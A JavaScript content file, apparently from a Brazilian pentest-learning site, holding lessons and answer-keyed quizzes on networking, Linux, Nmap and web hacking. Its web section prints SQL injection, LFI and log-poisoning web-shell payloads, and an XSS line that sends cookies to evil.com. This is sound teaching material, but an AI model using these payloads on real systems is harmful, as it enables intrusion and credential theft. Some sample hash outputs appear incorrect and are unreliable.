/* ================================================
   HACKER ROADMAP BR — content.js
   Conteúdo educacional + Exercícios interativos
   ================================================ */
'use strict';

const MODULE_CONTENT = {

  // ══════════════════════════════════════════════
  fundamentos: {
    study: `<div class="study-section">
  <h3 class="study-h3">🌐 Como a Internet Funciona</h3>
  <p class="study-p">A internet é uma rede global de computadores que se comunicam através de protocolos padronizados. O modelo <strong>TCP/IP</strong> é a espinha dorsal dessa comunicação.</p>
  <div class="study-diagram">
    <div class="diag-row">
      <div class="diag-box cyan">Aplicação<br/><small>HTTP, DNS, FTP, SMTP</small></div>
      <div class="diag-arrow">↕</div>
      <div class="diag-box green">Transporte<br/><small>TCP (confiável), UDP (rápido)</small></div>
      <div class="diag-arrow">↕</div>
      <div class="diag-box purple">Internet<br/><small>IP, ICMP, ARP</small></div>
      <div class="diag-arrow">↕</div>
      <div class="diag-box yellow">Enlace / Física<br/><small>Ethernet, Wi-Fi, cabos</small></div>
    </div>
  </div>

  <h3 class="study-h3">📦 Modelo OSI — 7 Camadas</h3>
  <div class="osi-table">
    <div class="osi-row"><span class="osi-num">7</span><span class="osi-name">Aplicação</span><span class="osi-ex">HTTP, SMTP, DNS, FTP, SSH — interação com usuário</span></div>
    <div class="osi-row"><span class="osi-num">6</span><span class="osi-name">Apresentação</span><span class="osi-ex">SSL/TLS, JPEG, ASCII — formatação e criptografia</span></div>
    <div class="osi-row"><span class="osi-num">5</span><span class="osi-name">Sessão</span><span class="osi-ex">NetBIOS, RPC — controle de sessões</span></div>
    <div class="osi-row"><span class="osi-num">4</span><span class="osi-name">Transporte</span><span class="osi-ex">TCP (confiável, 3-way handshake), UDP (sem garantia)</span></div>
    <div class="osi-row"><span class="osi-num">3</span><span class="osi-name">Rede</span><span class="osi-ex">IP, ICMP — endereçamento e roteamento. Opera em Roteadores.</span></div>
    <div class="osi-row"><span class="osi-num">2</span><span class="osi-name">Enlace</span><span class="osi-ex">MAC Address, Ethernet — opera em Switches</span></div>
    <div class="osi-row"><span class="osi-num">1</span><span class="osi-name">Física</span><span class="osi-ex">Cabos, sinais elétricos, ondas de rádio</span></div>
  </div>

  <h3 class="study-h3">🔐 CIA Triad — Os 3 Pilares da Segurança</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>🔒 CONFIDENCIALIDADE</h4><p>Apenas pessoas autorizadas acessam a informação.<br/><em>Mecanismos: criptografia, controle de acesso, VPN, MFA</em></p></div>
    <div class="info-card"><h4>✅ INTEGRIDADE</h4><p>Dados não foram alterados de forma não autorizada.<br/><em>Mecanismos: hashes (SHA-256), assinaturas digitais, checksums</em></p></div>
    <div class="info-card"><h4>⚡ DISPONIBILIDADE</h4><p>Sistema acessível quando necessário.<br/><em>Mecanismos: redundância, backups, proteção DDoS, failover</em></p></div>
  </div>

  <h3 class="study-h3">🔑 Criptografia na Prática</h3>
  <div class="code-block"><span class="comment"># HASH — função unidirecional (sem volta)</span>
<span class="cmd">echo -n "senha123" | md5sum</span>
<span class="output">a665a45920422f9d417e4867efdc4fb8  -</span>
<span class="cmd">echo -n "senha123" | sha256sum</span>
<span class="output">ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f  -</span>

<span class="comment"># Base64 — encoding (NÃO é criptografia!)</span>
<span class="cmd">echo -n "admin:senha" | base64</span>
<span class="output">YWRtaW46c2VuaGE=</span>
<span class="cmd">echo "YWRtaW46c2VuaGE=" | base64 -d</span>
<span class="output">admin:senha</span>

<span class="comment"># Verificar integridade de arquivo</span>
<span class="cmd">sha256sum kali-linux.iso > kali.sha256</span>
<span class="cmd">sha256sum -c kali.sha256</span>
<span class="output">kali-linux.iso: OK</span></div>

  <div class="alert-box alert-warn">💡 MD5 e SHA1 são inseguros para senhas. Use <strong>bcrypt</strong>, <strong>scrypt</strong> ou <strong>Argon2</strong> em aplicações modernas.</div>

  <h3 class="study-h3">🖥️ Configurando seu Lab</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>VIRTUALBOX NETWORK MODES</h4><ul>
      <li><strong>NAT</strong> — VM acessa internet, host não alcança VM</li>
      <li><strong>Bridged</strong> — VM na mesma rede do host</li>
      <li><strong>Host-Only</strong> — VM isolada, só fala com host</li>
      <li><strong>Internal</strong> — VMs falam entre si, isoladas</li>
    </ul></div>
    <div class="info-card"><h4>SETUP RECOMENDADO</h4><ul>
      <li>Kali Linux (atacante) — Host-Only</li>
      <li>Metasploitable2 (alvo) — Host-Only</li>
      <li>Windows 10 (alvo) — Host-Only</li>
      <li>Tirar snapshot antes de cada lab!</li>
    </ul></div>
  </div>
</div>`,

    exercises: [
      { id: 'fund_q1', type: 'quiz',
        question: 'Qual camada do modelo OSI é responsável pelo endereçamento IP e roteamento entre redes diferentes?',
        options: ['Camada 2 — Enlace (switches)', 'Camada 3 — Rede (roteadores)', 'Camada 4 — Transporte', 'Camada 7 — Aplicação'],
        answer: 1,
        explanation: 'A Camada 3 (Rede) cuida do endereçamento IP e roteamento de pacotes entre redes. Roteadores operam nessa camada usando endereços IP para decidir o melhor caminho.'
      },
      { id: 'fund_q2', type: 'quiz',
        question: 'O que representa o "I" do CIA Triad?',
        options: ['Internet', 'Integridade', 'Identificação', 'Infraestrutura'],
        answer: 1,
        explanation: 'Integridade (Integrity) garante que os dados não foram alterados de forma não autorizada. Mecanismos: hashes SHA-256, assinaturas digitais, checksums, logs de auditoria.'
      },
      { id: 'fund_q3', type: 'quiz',
        question: 'Qual a diferença fundamental entre TCP e UDP?',
        options: [
          'TCP é mais rápido que UDP em todos os cenários',
          'UDP garante entrega dos pacotes, TCP não',
          'TCP garante entrega via 3-way handshake; UDP é mais rápido mas sem garantia de entrega',
          'Ambos funcionam da mesma forma no nível de aplicação'
        ],
        answer: 2,
        explanation: 'TCP: SYN → SYN-ACK → ACK. Garante entrega ordenada e retransmite pacotes perdidos. UDP: sem conexão, sem garantia — usado em vídeo, jogos, DNS, onde velocidade importa mais que confiabilidade.'
      },
      { id: 'fund_q4', type: 'fill',
        question: 'O comando para gerar hash SHA-256 de um arquivo no Linux é: __________ arquivo.txt',
        answer: 'sha256sum',
        explanation: 'sha256sum gera o hash SHA-256. Família: md5sum (MD5, inseguro), sha1sum (SHA-1, inseguro), sha256sum (seguro), sha512sum (mais seguro, mais lento).'
      },
      { id: 'fund_q5', type: 'quiz',
        question: 'Base64 é uma forma de criptografia?',
        options: ['Sim, criptografia simétrica', 'Não — é apenas encoding (codificação reversível sem chave)', 'Sim, criptografia assimétrica', 'Depende da implementação'],
        answer: 1,
        explanation: 'Base64 é ENCODING, não criptografia. Qualquer um pode decodificar sem chave. É usado para representar binário em texto (emails, JWT, headers HTTP). Nunca use para "proteger" dados sensíveis.'
      },
      { id: 'fund_q6', type: 'quiz',
        question: 'Qual protocolo converte nomes de domínio (ex: google.com) em endereços IP?',
        options: ['HTTP — HyperText Transfer Protocol', 'FTP — File Transfer Protocol', 'DNS — Domain Name System', 'ARP — Address Resolution Protocol'],
        answer: 2,
        explanation: 'DNS (Domain Name System) traduz nomes legíveis (google.com) em IPs (142.250.185.46). Funciona na porta 53 UDP/TCP. Vulnerabilidades: DNS spoofing, zone transfer, subdomain enumeration.'
      },
      { id: 'fund_q7', type: 'quiz',
        question: 'No modo "Host-Only" do VirtualBox, o que é possível?',
        options: [
          'A VM acessa a internet normalmente',
          'A VM fica na mesma rede física que o host',
          'A VM se comunica apenas com o host e outras VMs Host-Only — sem internet',
          'As VMs ficam completamente isoladas, nem o host alcança'
        ],
        answer: 2,
        explanation: 'Host-Only: cria uma rede privada entre host e VMs. Perfeito para labs de pentest — as VMs alvo ficam isoladas da internet mas acessíveis do Kali. Mais seguro que Bridged para testes.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  linux: {
    study: `<div class="study-section">
  <h3 class="study-h3">📁 Hierarquia do Filesystem Linux (FHS)</h3>
  <div class="osi-table">
    <div class="osi-row"><span class="osi-name" style="color:var(--green)">/</span><span class="osi-ex">Raiz — ponto de partida de tudo no sistema</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/etc</span><span class="osi-ex">Configurações do sistema: passwd, shadow, cron, ssh, nginx, sudoers</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/var/log</span><span class="osi-ex">Logs do sistema: auth.log, syslog, apache2/access.log</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/tmp</span><span class="osi-ex">Temporário — world-writable! Alvo para uploads de exploits</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--yellow)">/root</span><span class="osi-ex">Home do root — contém root.txt nos CTFs!</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/proc</span><span class="osi-ex">Filesystem virtual: /proc/version (kernel), /proc/net/tcp (conexões)</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/home/user</span><span class="osi-ex">Home do usuário: .ssh/, .bash_history, .bashrc</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">/usr/bin, /bin</span><span class="osi-ex">Binários executáveis do sistema</span></div>
  </div>

  <h3 class="study-h3">🔐 Permissões Linux — Dominando chmod</h3>
  <div class="code-block"><span class="comment"># Lendo permissões: -rwxr-xr--</span>
<span class="output">- rwx r-x r--</span>
<span class="output">│ │   │   └── others: r-- = 4 (leitura)</span>
<span class="output">│ │   └────── group:  r-x = 5 (leitura+execução)</span>
<span class="output">│ └────────── owner:  rwx = 7 (tudo)</span>
<span class="output">└──────────── tipo: - arquivo, d diretório, l link</span>

<span class="comment"># chmod numérico (r=4, w=2, x=1)</span>
<span class="cmd">chmod 755 script.sh</span>   <span class="comment"># rwxr-xr-x — padrão para scripts</span>
<span class="cmd">chmod 644 arquivo.txt</span> <span class="comment"># rw-r--r-- — padrão para arquivos</span>
<span class="cmd">chmod 600 id_rsa</span>      <span class="comment"># rw------- — OBRIGATÓRIO para chave SSH!</span>
<span class="cmd">chmod 777 /tmp/teste</span>  <span class="comment"># rwxrwxrwx — PERIGOSO!</span>

<span class="comment"># SUID bit — executa como DONO do arquivo (alvo de PrivEsc!)</span>
<span class="cmd">find / -perm -4000 2>/dev/null</span>
<span class="output">/usr/bin/passwd  (SUID root — normal)</span>
<span class="output">/usr/bin/python3 (SUID root — VULNERÁVEL!)</span></div>

  <h3 class="study-h3">⚡ Comandos Críticos para Pentest</h3>
  <div class="code-block"><span class="comment"># Reconhecimento do sistema</span>
<span class="cmd">id && whoami && hostname</span>
<span class="cmd">uname -a</span>                         <span class="comment"># kernel version</span>
<span class="cmd">cat /etc/os-release</span>              <span class="comment"># distro</span>
<span class="cmd">cat /etc/passwd | cut -d: -f1,3</span>  <span class="comment"># usuários + UIDs</span>
<span class="cmd">awk -F: '$3 == 0' /etc/passwd</span>    <span class="comment"># usuários UID=0 (root)</span>

<span class="comment"># Procurar arquivos sensíveis</span>
<span class="cmd">find / -name "*.txt" -readable 2>/dev/null | grep -i "pass\|cred\|secret"</span>
<span class="cmd">find / -name "id_rsa" 2>/dev/null</span>
<span class="cmd">grep -r "password" /var/www/ 2>/dev/null</span>
<span class="cmd">cat ~/.bash_history</span>

<span class="comment"># Rede e processos</span>
<span class="cmd">ss -tulpn</span>           <span class="comment"># portas abertas + processos</span>
<span class="cmd">ps aux</span>              <span class="comment"># todos os processos rodando</span>
<span class="cmd">env</span>                 <span class="comment"># variáveis de ambiente (pode ter creds!)</span>
<span class="cmd">cat /etc/hosts</span>      <span class="comment"># hosts internos</span></div>

  <h3 class="study-h3">📜 Bash Scripting para Hacking</h3>
  <div class="code-block"><span class="comment">#!/bin/bash</span>
<span class="comment"># Ping sweep — descobrir hosts ativos</span>
<span class="cmd">for ip in 192.168.1.{1..254}; do</span>
<span class="cmd">  ping -c1 -W1 "$ip" &>/dev/null && echo "[+] $ip ALIVE" &</span>
<span class="cmd">done; wait</span>

<span class="comment"># Verificar portas comuns</span>
<span class="cmd">for port in 21 22 23 25 80 443 445 3306 3389; do</span>
<span class="cmd">  (echo >/dev/tcp/TARGET/$port) 2>/dev/null \</span>
<span class="cmd">    && echo "PORT $port OPEN"</span>
<span class="cmd">done</span>

<span class="comment"># Processar wordlist</span>
<span class="cmd">while IFS= read -r word; do</span>
<span class="cmd">  result=$(curl -s -o /dev/null -w "%{http_code}" \</span>
<span class="cmd">    "http://target.com/$word")</span>
<span class="cmd">  [ "$result" != "404" ] && echo "[+] /$word ($result)"</span>
<span class="cmd">done < wordlist.txt</span></div>
</div>`,

    exercises: [
      { id: 'linux_q1', type: 'quiz',
        question: 'O que o bit SUID faz em um binário Linux?',
        options: [
          'Permite que qualquer usuário delete o arquivo',
          'O binário é executado com os privilégios do DONO do arquivo, independente de quem executou',
          'Define o arquivo como somente leitura para o grupo',
          'Cria um link simbólico automático para /bin'
        ],
        answer: 1,
        explanation: 'SUID (chmod 4755): o binário roda com UID do dono. Ex: /usr/bin/passwd tem SUID de root — qualquer usuário pode alterar sua senha porque passwd roda como root. Se um script customizado tem SUID root = PrivEsc!'
      },
      { id: 'linux_q2', type: 'fill',
        question: 'Qual comando lista todas as portas TCP/UDP em escuta (listening) com os processos associados?',
        answer: 'ss -tulpn',
        explanation: 'ss -tulpn: -t (TCP), -u (UDP), -l (listening), -p (processo), -n (numérico). Alternativa antiga: netstat -tulpn. Útil para ver serviços internos não expostos externamente.'
      },
      { id: 'linux_q3', type: 'quiz',
        question: 'chmod 600 id_rsa — por que essa permissão é obrigatória para chaves SSH privadas?',
        options: [
          'Para permitir que outros usuários usem a chave',
          'SSH recusa usar a chave se ela for legível por outros usuários (segurança: somente o dono lê/escreve)',
          'Para criptografar a chave automaticamente',
          'Apenas por convenção, não há motivo técnico'
        ],
        answer: 1,
        explanation: 'O cliente SSH verifica as permissões da chave privada. Se for legível por outros (ex: 644), erro: "UNPROTECTED PRIVATE KEY FILE" e recusa conectar. 600 = rw------- = apenas o dono lê/escreve.'
      },
      { id: 'linux_q4', type: 'quiz',
        question: 'Onde ficam os hashes de senhas dos usuários em sistemas Linux modernos?',
        options: ['/etc/passwd (legível por todos)', '/etc/shadow (apenas root lê)', '/var/log/auth.log', '/home/.passwords'],
        answer: 1,
        explanation: '/etc/shadow armazena hashes. /etc/passwd tem "x" indicando que a senha está no shadow. Apenas root e grupo shadow leem o shadow. Formato: $ID$salt$hash onde ID indica algoritmo (6=SHA-512).'
      },
      { id: 'linux_q5', type: 'quiz',
        question: 'Qual comando encontra todos os binários com SUID bit ativo (alvo de PrivEsc)?',
        options: [
          'ls -la / | grep "+s"',
          'find / -perm -4000 2>/dev/null',
          'locate suid /usr/bin',
          'grep -r "SUID" /etc/permissions'
        ],
        answer: 1,
        explanation: 'find / -perm -4000: busca arquivos com o bit 4000 (SUID) ativado. 2>/dev/null descarta "Permission denied". Resultado: lista de candidatos para PrivEsc. Consulte GTFOBins para cada binário encontrado.'
      },
      { id: 'linux_q6', type: 'fill',
        question: 'Para ler apenas a 1ª coluna (usuários) do /etc/passwd separada por ":", o comando é:',
        answer: 'cut -d: -f1 /etc/passwd',
        explanation: 'cut -d: define delimitador como ":", -f1 seleciona campo 1 (nome do usuário). Alternativa: awk -F: \'{print $1}\' /etc/passwd. Para ver usuários com shell: grep -v "nologin\\|false" /etc/passwd'
      },
      { id: 'linux_q7', type: 'quiz',
        question: 'Por que verificar o ~/.bash_history durante um pentest?',
        options: [
          'Para ver os comandos executados — pode revelar senhas digitadas, IPs internos, comandos administrativos',
          'Apenas para saber qual versão de bash está instalada',
          'Para verificar se o usuário tem permissões de sudo',
          'O bash_history é criptografado e não tem valor'
        ],
        answer: 0,
        explanation: 'bash_history registra comandos executados. Frequentemente contém: senhas em texto claro (mysql -u root -pSENHA), IPs internos, chaves de API exportadas, caminhos de arquivos sensíveis. Primeira coisa a verificar após acesso inicial!'
      }
    ]
  },

  // ══════════════════════════════════════════════
  networking: {
    study: `<div class="study-section">
  <h3 class="study-h3">🤝 TCP Three-Way Handshake</h3>
  <div class="study-diagram">
    <div class="diag-flow">
      <div class="flow-step cyan">1. Cliente → Servidor: <strong>SYN</strong><br/><small>seq=x — "quero conectar"</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step green">2. Servidor → Cliente: <strong>SYN-ACK</strong><br/><small>seq=y, ack=x+1 — "ok, pode vir"</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step cyan">3. Cliente → Servidor: <strong>ACK</strong><br/><small>ack=y+1 — conexão estabelecida!</small></div>
    </div>
  </div>
  <div class="alert-box alert-info">🔍 O Nmap SYN scan (-sS) envia SYN e analisa a resposta SEM completar o handshake → mais silencioso (stealth).</div>

  <h3 class="study-h3">📡 Portas e Serviços — O que Atacar</h3>
  <div class="osi-table">
    <div class="osi-row"><span class="osi-num" style="color:var(--red)">21</span><span class="osi-name">FTP</span><span class="osi-ex">Transferência de arquivos — testar anonymous login, versões vulneráveis</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--green)">22</span><span class="osi-name">SSH</span><span class="osi-ex">Shell seguro — brute force, chaves fracas, versões antigas (OpenSSH &lt; 7)</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--cyan)">25</span><span class="osi-name">SMTP</span><span class="osi-ex">Email — VRFY/EXPN para enumerar usuários válidos</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--cyan)">53</span><span class="osi-name">DNS</span><span class="osi-ex">Zona de transferência (AXFR), enum de subdomínios</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--green)">80/443</span><span class="osi-name">HTTP/S</span><span class="osi-ex">Web — maior superfície de ataque (SQLi, XSS, LFI, RCE...)</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--yellow)">445</span><span class="osi-name">SMB</span><span class="osi-ex">File sharing Windows — EternalBlue (MS17-010), relay, null session</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--yellow)">3306</span><span class="osi-name">MySQL</span><span class="osi-ex">Banco de dados — credenciais default (root sem senha), SQLi</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--red)">3389</span><span class="osi-name">RDP</span><span class="osi-ex">Remote Desktop — brute force, BlueKeep (CVE-2019-0708)</span></div>
    <div class="osi-row"><span class="osi-num" style="color:var(--purple)">5985</span><span class="osi-name">WinRM</span><span class="osi-ex">Windows Remote Management — evil-winrm com credenciais/hashes</span></div>
  </div>

  <h3 class="study-h3">🗺️ Nmap — O Manual Completo</h3>
  <div class="code-block"><span class="comment"># Scan completo de um alvo — padrão de todo pentest</span>
<span class="cmd">nmap -sV -sC -p- -T4 -oN nmap_full.txt 192.168.1.100</span>
<span class="comment">#     │    │   │   └── T4=agressivo, T1=furtivo</span>
<span class="comment">#     │    │   └── todas as 65535 portas</span>
<span class="comment">#     │    └── scripts NSE default (enum, banners)</span>
<span class="comment">#     └── versão dos serviços (-sV)</span>

<span class="comment"># Tipos de scan</span>
<span class="cmd">nmap -sS TARGET</span>   <span class="comment"># SYN/stealth (root) — mais comum</span>
<span class="cmd">nmap -sT TARGET</span>   <span class="comment"># TCP Connect (sem root)</span>
<span class="cmd">nmap -sU -p 53,161,162,500 TARGET</span>  <span class="comment"># UDP scan</span>
<span class="cmd">nmap -sn 192.168.1.0/24</span>  <span class="comment"># ping scan — descobrir hosts</span>

<span class="comment"># Scripts NSE mais úteis</span>
<span class="cmd">nmap --script=ftp-anon TARGET</span>        <span class="comment"># FTP anonymous?</span>
<span class="cmd">nmap --script=smb-enum-shares TARGET</span> <span class="comment"># SMB shares</span>
<span class="cmd">nmap --script=http-title TARGET</span>      <span class="comment"># títulos HTTP</span>
<span class="cmd">nmap --script=vuln TARGET</span>            <span class="comment"># ⚠️ barulhento!</span></div>

  <h3 class="study-h3">📊 Subnetting Rápido</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>CIDR → HOSTS</h4><ul>
      <li>/8  → 16.777.214 hosts</li>
      <li>/16 → 65.534 hosts</li>
      <li>/24 → 254 hosts ← mais comum</li>
      <li>/25 → 126 hosts</li>
      <li>/30 → 2 hosts (ponto-a-ponto)</li>
      <li>/32 → 1 host (host específico)</li>
    </ul></div>
    <div class="info-card"><h4>WIRESHARK FILTROS</h4><ul>
      <li>http — todo HTTP</li>
      <li>tcp.port == 443</li>
      <li>ip.addr == 192.168.1.1</li>
      <li>http.request.method == "POST"</li>
      <li>dns — consultas DNS</li>
      <li>!(arp or dns) — limpar ruído</li>
    </ul></div>
  </div>
</div>`,

    exercises: [
      { id: 'net_q1', type: 'quiz',
        question: 'Qual flag do Nmap realiza um SYN scan (stealth scan)?',
        options: ['-sT (TCP Connect)', '-sS (SYN/Stealth)', '-sU (UDP)', '-sN (NULL)'],
        answer: 1,
        explanation: '-sS: envia SYN, recebe SYN-ACK (aberta) ou RST (fechada), MAS não completa o handshake. Não aparece nos logs de aplicação (só no firewall). Requer root/admin. É o padrão do Nmap com root.'
      },
      { id: 'net_q2', type: 'quiz',
        question: 'Uma porta retorna RST/ACK no Nmap. Qual é o estado correto?',
        options: ['open — serviço ativo', 'filtered — firewall bloqueando', 'closed — porta fechada, host respondeu', 'open|filtered — incerto'],
        answer: 2,
        explanation: 'RST = CLOSED: o host existe e respondeu, mas nenhum serviço escuta essa porta. "filtered" = sem resposta ou ICMP unreachable (firewall descartando). "open" = SYN-ACK recebido.'
      },
      { id: 'net_q3', type: 'fill',
        question: 'Qual porta padrão o protocolo SMB usa no Windows moderno?',
        answer: '445',
        explanation: 'SMB usa porta 445/TCP. Porta 139 era NetBIOS over TCP/IP (legado). SMB é alvo de EternalBlue (MS17-010), que explorou o WannaCry em 2017. Sempre enumerar com enum4linux, smbclient e crackmapexec.'
      },
      { id: 'net_q4', type: 'quiz',
        question: 'No modelo OSI, em qual camada opera um Switch de rede?',
        options: ['Camada 1 — Física', 'Camada 2 — Enlace (MAC)', 'Camada 3 — Rede (IP)', 'Camada 4 — Transporte'],
        answer: 1,
        explanation: 'Switches L2 usam endereços MAC (Camada 2) para encaminhar quadros dentro da mesma rede. Roteadores usam IPs (Camada 3) para rotear entre redes. Switches L3 (multi-layer) operam em ambas.'
      },
      { id: 'net_q5', type: 'quiz',
        question: '"nmap -sn 192.168.1.0/24" — o que esse comando faz?',
        options: [
          'Escaneia todas as portas da rede /24',
          'Faz apenas host discovery (ping scan) sem escanear portas',
          'Escaneia a porta 24 de toda a rede',
          'Desabilita DNS resolution no scan'
        ],
        answer: 1,
        explanation: '-sn (no port scan): descoberta de hosts via ICMP echo, TCP SYN/ACK e ARP (na mesma rede). Rápido para mapear hosts ativos. Depois: nmap -sV -sC nos IPs encontrados.'
      },
      { id: 'net_q6', type: 'fill',
        question: 'Quantos hosts utilizáveis existem em uma rede /24?',
        answer: '254',
        explanation: '/24 = 256 endereços. Menos 1 (endereço de rede, ex: .0) e 1 (broadcast, ex: .255) = 254 hosts utilizáveis. Fórmula: 2^(32-prefixo) - 2.'
      },
      { id: 'net_q7', type: 'quiz',
        question: 'Qual protocolo usa a porta 53 e para que serve?',
        options: [
          'HTTP — transferência de páginas web',
          'DNS — resolução de nomes para IPs',
          'SMTP — envio de emails',
          'FTP — transferência de arquivos'
        ],
        answer: 1,
        explanation: 'DNS (Domain Name System) usa porta 53 UDP (consultas) e TCP (zone transfers). Em pentest: testar AXFR (zone transfer), enumerar subdomínios, DNS cache poisoning.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  webhacking: {
    study: `<div class="study-section">
  <h3 class="study-h3">🌐 HTTP — Anatomia Completa</h3>
  <div class="code-block"><span class="comment"># Requisição HTTP</span>
<span class="flag">POST /login HTTP/1.1</span>
<span class="flag">Host: target.com</span>
<span class="flag">Content-Type: application/x-www-form-urlencoded</span>
<span class="flag">Cookie: session=abc123; csrftoken=xyz</span>
<span class="flag">Content-Length: 29</span>
<span class="flag"></span>
<span class="flag">username=admin&password=1234</span>

<span class="comment"># Resposta HTTP</span>
<span class="flag">HTTP/1.1 302 Found</span>
<span class="flag">Location: /dashboard</span>
<span class="flag">Set-Cookie: session=NEW_TOKEN; HttpOnly; Secure; SameSite=Strict</span></div>

  <h3 class="study-h3">💉 SQL Injection — Do Básico ao Union</h3>
  <div class="code-block"><span class="comment"># Código PHP VULNERÁVEL</span>
<span class="flag">$q = "SELECT * FROM users WHERE user='$_GET[u]' AND pass='$_GET[p]'";</span>

<span class="comment"># 1. Teste básico de injeção</span>
<span class="cmd">?u=admin'--+-&p=qualquer</span>
<span class="comment"># Query: WHERE user='admin'--+' AND pass='qualquer'</span>
<span class="comment"># O -- comenta o resto → login sem senha!</span>

<span class="comment"># 2. Boolean-based — descobrir estrutura</span>
<span class="cmd">?u=admin' AND 1=1--+-</span>  <span class="output">→ verdadeiro (retorna dados)</span>
<span class="cmd">?u=admin' AND 1=2--+-</span>  <span class="output">→ falso (sem dados)</span>

<span class="comment"># 3. UNION-based — extrair dados</span>
<span class="cmd">?u=' ORDER BY 3--+-</span>      <span class="comment"># descobrir nº de colunas</span>
<span class="cmd">?u=' UNION SELECT 1,2,3--+-</span>
<span class="cmd">?u=' UNION SELECT user(),database(),version()--+-</span>
<span class="cmd">?u=' UNION SELECT table_name,2,3 FROM information_schema.tables--+-</span>
<span class="cmd">?u=' UNION SELECT username,password,3 FROM users--+-</span></div>

  <h3 class="study-h3">🔥 XSS — Cross-Site Scripting</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>REFLECTED XSS</h4><p>Payload na URL → executa na resposta imediata. Vítima precisa clicar no link.<br/><br/><code style="color:var(--green);font-size:11px">/search?q=&lt;script&gt;alert(document.cookie)&lt;/script&gt;</code></p></div>
    <div class="info-card"><h4>STORED XSS</h4><p>Payload salvo no BD → executa para TODOS os visitantes. Mais perigoso.<br/><br/><code style="color:var(--red);font-size:11px">&lt;img src=x onerror="fetch('https://evil.com/c?c='+document.cookie)"&gt;</code></p></div>
    <div class="info-card"><h4>DOM XSS</h4><p>Manipula DOM via JS client-side sem passar pelo servidor.<br/><br/><code style="color:var(--yellow);font-size:11px">document.write(location.hash.slice(1)) → #&lt;img src=x onerror=alert(1)&gt;</code></p></div>
  </div>

  <h3 class="study-h3">📂 LFI / Path Traversal</h3>
  <div class="code-block"><span class="comment"># LFI básico</span>
<span class="cmd">?page=../../../../etc/passwd</span>
<span class="cmd">?file=....//....//....//etc/shadow</span>

<span class="comment"># LFI + PHP wrappers</span>
<span class="cmd">?page=php://filter/convert.base64-encode/resource=config.php</span>
<span class="comment"># Decodificar o base64 para ver o código PHP!</span>

<span class="comment"># LFI → RCE via log poisoning</span>
<span class="comment"># 1. Injetar PHP no User-Agent (vai pro log)</span>
<span class="cmd">curl -H "User-Agent: &lt;?php system(\$_GET['cmd']); ?&gt;" http://target.com/</span>
<span class="comment"># 2. Incluir o log via LFI</span>
<span class="cmd">?page=/var/log/apache2/access.log&cmd=id</span>
<span class="output">uid=33(www-data) gid=33(www-data)</span></div>

  <div class="alert-box alert-danger">🚨 SEMPRE teste em ambientes autorizados: DVWA, WebGoat, Juice Shop, PortSwigger Labs, HackTheBox.</div>
</div>`,

    exercises: [
      { id: 'web_q1', type: 'quiz',
        question: "Qual payload SQL Injection bypassa uma autenticação simples (WHERE user='' AND pass='')?",
        options: [
          "admin' AND 1=1",
          "' OR '1'='1",
          "' OR 1=1-- -",
          "1; DROP TABLE users--"
        ],
        answer: 2,
        explanation: "' OR 1=1-- - faz a query: WHERE user='' OR 1=1-- - AND pass='...'. O OR 1=1 é sempre verdadeiro, retornando o primeiro usuário. O -- - comenta a verificação de senha. Variação: ' OR '1'='1"
      },
      { id: 'web_q2', type: 'quiz',
        question: 'Qual tipo de XSS é mais perigoso pois afeta TODOS os usuários que acessam a página?',
        options: ['Reflected XSS — precisa clicar no link', 'DOM XSS — só client-side', 'Stored XSS — salvo no banco de dados', 'Blind XSS — sem feedback visual'],
        answer: 2,
        explanation: 'Stored XSS (Persistente): payload salvo no BD, executado para QUALQUER visitante sem precisar de link especial. Exemplos: comentários, posts, nome de perfil. Impacto massivo: roubo de cookies de todos os usuários.'
      },
      { id: 'web_q3', type: 'fill',
        question: 'No MySQL, qual sequência comenta o restante de uma query SQL em SQL Injection?',
        answer: '-- -',
        explanation: 'MySQL: -- - (traço traço espaço traço). Também funciona: #. MSSQL/Oracle: -- (dois traços). O espaço após -- é obrigatório no MySQL para ser reconhecido como comentário.'
      },
      { id: 'web_q4', type: 'quiz',
        question: 'O que é CSRF (Cross-Site Request Forgery)?',
        options: [
          'Injeção de scripts maliciosos em páginas web',
          'Força o browser da vítima autenticada a fazer requisições indesejadas em outro site',
          'Interceptação de tráfego HTTPS via MitM',
          'Brute force de sessões HTTP'
        ],
        answer: 1,
        explanation: 'CSRF explora a confiança do servidor no browser do usuário autenticado. Vítima visita página maliciosa → página faz requisição silenciosa para banco.com/transferir?valor=1000 usando os cookies da vítima.'
      },
      { id: 'web_q5', type: 'quiz',
        question: 'Qual PHP wrapper permite ler código fonte de arquivos PHP via LFI (sem executar)?',
        options: [
          '?page=file:///etc/passwd',
          '?page=php://filter/convert.base64-encode/resource=config.php',
          '?page=data://text/plain,<?php phpinfo(); ?>',
          '?page=expect://id'
        ],
        answer: 1,
        explanation: 'php://filter/convert.base64-encode/resource=FILE: o PHP converte o arquivo para base64 ANTES de incluir, então o código não executa — é retornado como texto. Decodifique o base64 para ver o código PHP com credenciais!'
      },
      { id: 'web_q6', type: 'quiz',
        question: 'O que protege efetivamente contra CSRF?',
        options: [
          'Usar HTTPS em vez de HTTP',
          'CSRF Token: valor secreto e único por sessão que o atacante não consegue adivinhar',
          'Validar o User-Agent do browser',
          'Usar POST em vez de GET'
        ],
        answer: 1,
        explanation: 'CSRF Token: gerado pelo servidor, incluído em formulários, validado em cada requisição. Atacante não consegue adivinhar o token. Complemento: SameSite=Strict no cookie impede envio cross-origin.'
